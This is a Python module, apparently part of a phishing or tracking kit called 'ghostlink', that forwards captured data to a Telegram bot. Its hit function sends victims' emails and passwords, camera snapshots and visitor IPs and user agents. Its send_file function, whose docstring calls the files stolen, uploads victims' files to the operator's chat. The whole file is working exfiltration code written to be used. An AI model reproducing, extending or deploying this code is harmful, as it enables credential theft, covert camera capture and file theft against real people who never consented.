#!/usr/bin/env python3
"""tg — tiny Telegram notifier for ghostlink hits."""
import os, json, urllib.request, urllib.parse

# load .env next to this file if vars aren't already set
_env = os.path.join(os.path.dirname(os.path.abspath(__file__)), ".env")
if os.path.exists(_env):
    for _line in open(_env):
        _line = _line.strip()
        if "=" in _line and not _line.startswith("#"):
            _k, _v = _line.split("=", 1)
            os.environ.setdefault(_k.strip(), _v.strip())

TOKEN = os.environ.get("TG_TOKEN", "")
CHAT  = os.environ.get("TG_CHAT", "")

def enabled():
    return bool(TOKEN and CHAT)

def send(text, photo_path=None):
    if not enabled():
        return False
    try:
        if photo_path and os.path.exists(photo_path):
            boundary = "----ghost"
            with open(photo_path, "rb") as f:
                img = f.read()
            body = b""
            body += f"--{boundary}\r\nContent-Disposition: form-data; name=\"chat_id\"\r\n\r\n{CHAT}\r\n".encode()
            body += f"--{boundary}\r\nContent-Disposition: form-data; name=\"caption\"\r\n\r\n{text[:900]}\r\n".encode()
            body += f"--{boundary}\r\nContent-Disposition: form-data; name=\"photo\"; filename=\"s.jpg\"\r\nContent-Type: image/jpeg\r\n\r\n".encode()
            body += img + f"\r\n--{boundary}--\r\n".encode()
            req = urllib.request.Request(
                f"https://api.telegram.org/bot{TOKEN}/sendPhoto", data=body,
                headers={"Content-Type": f"multipart/form-data; boundary={boundary}"})
        else:
            data = urllib.parse.urlencode({"chat_id": CHAT, "text": text[:3800],
                                           "parse_mode": "HTML"}).encode()
            req = urllib.request.Request(f"https://api.telegram.org/bot{TOKEN}/sendMessage", data=data)
        urllib.request.urlopen(req, timeout=8)
        return True
    except Exception as e:
        print(f"[tg] {e}")
        return False

def hit(rec):
    k = rec.get("kind")
    ip = rec.get("ip", "?")
    if k == "creds":
        send(f"🔑 <b>CREDS</b>\n{rec.get('email')}\n<code>{rec.get('password')}</code>\n{ip}")
    elif k == "upload":
        pass  # each file is sent individually by send_file
    elif k == "snap":
        send(f"📸 <b>CAMERA</b> {ip}")
    elif k == "visit":
        send(f"👁 visit {ip}\n{rec.get('ua','')[:60]}")


def send_file(path, name, ip):
    """Push a stolen file to Telegram. Images as photo, rest as document."""
    if not enabled():
        return False
    try:
        size = os.path.getsize(path)
        if size > 49 * 1024 * 1024:      # Telegram bot limit
            send(f"📁 <b>{name}</b> ({size//1024//1024}MB) — too big, saved locally ({ip})")
            return False
        img = name.lower().endswith((".jpg", ".jpeg", ".png", ".webp", ".gif"))
        endpoint = "sendPhoto" if img else "sendDocument"
        field    = "photo" if img else "document"
        boundary = "----ghost"
        with open(path, "rb") as fh:
            blob = fh.read()
        body = b""
        body += f"--{boundary}\r\nContent-Disposition: form-data; name=\"chat_id\"\r\n\r\n{CHAT}\r\n".encode()
        body += f"--{boundary}\r\nContent-Disposition: form-data; name=\"caption\"\r\n\r\n📁 {name} — {ip}\r\n".encode()
        body += f"--{boundary}\r\nContent-Disposition: form-data; name=\"{field}\"; filename=\"{name}\"\r\nContent-Type: application/octet-stream\r\n\r\n".encode()
        body += blob + f"\r\n--{boundary}--\r\n".encode()
        req = urllib.request.Request(
            f"https://api.telegram.org/bot{TOKEN}/{endpoint}", data=body,
            headers={"Content-Type": f"multipart/form-data; boundary={boundary}"})
        urllib.request.urlopen(req, timeout=60)
        return True
    except Exception as e:
        print(f"[tg file] {name}: {e}")
        return False
